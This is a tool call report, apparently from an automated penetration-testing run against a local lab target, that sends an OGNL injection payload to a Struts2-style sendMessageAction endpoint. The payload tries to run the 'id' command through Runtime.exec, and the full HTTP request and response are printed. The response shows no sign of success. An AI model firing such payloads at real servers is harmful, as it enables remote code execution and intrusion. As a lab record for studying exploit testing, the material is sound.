# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-10
- **Identifier**: try_ognl_param_injection
- **Call ID**: 3IiNf0tallQN0DMT4T20NCp0yJl

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: uid
method: POST
packet: "POST /sendMessageAction.action HTTP/1.1\r\nHost: 127.0.0.1:32806\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 187\r\n\r\nmessage=test&%23_memberAccess%5b%22allowStaticMethodAccess%22%5d=true&%23a=%40java.lang.Runtime%40getRuntime().exec('id').getInputStream()"
redirect-times: 3
show-request: "yes"
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32806/sendMessageAction.action (https=false)
[info] request packet (274 bytes):
POST /sendMessageAction.action HTTP/1.1
Host: 127.0.0.1:32806
Content-Type: application/x-www-form-urlencoded
Content-Length: 138

message=test&%23_memberAccess%5b%22allowStaticMethodAccess%22%5d=true&%23a=%40java.lang.Runtime%40getRuntime().exec('id').getInputStream()
[info] remote 127.0.0.1:32806 is open
[info] dns: 113ns, connect: 214.779µs, server: 5.142546ms, total: 5.748537ms
[info] response: HTTP/1.1 200 (body size: 1040)
[info] request packet [size:274] saved to /home/djx/yakit-projects/temp/http-request-2175212801.txt
[info] response packet [size:1257] saved to /home/djx/yakit-projects/temp/http-response-2076426125.txt
[info] response packet (1257 bytes):
HTTP/1.1 200
Set-Cookie: JSESSIONID=A11C78DF939057473C7A9DE07AAE68D6; Path=/; HttpOnly
Content-Type: text/html; charset=ISO-8859-1
Content-Language: en
Date: Thu, 03 Dec 2026 06:18:48 GMT
Content-Length: 1040


<!DOCTYPE html>
<html>
<head>
    <title>Success</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #f4f4f4;
            margin: 0;
            padding: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }
        .container {
            background-color: white;
            padding: 20px;
            border-radius: 10px;
            box-shadow: 0 0 10px rgba(0, 0, 0, 0.1);
            width: 400px;
        }
        h1 {
            color: #333;
            text-align: center;
        }
        h2 {
            color: #555;
        }
        p {
            color: #666;
            background-color: #e9ecef;
            padding: 10px;
            border-radius: 5px;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>Message registered successfully.</h1>
        
            <h2>Your message:</h2>
            <p>test</p>
        
    </div>
</body>
</html>


[info] searching keyword pattern: uid
``````````

## STDERR

(empty)
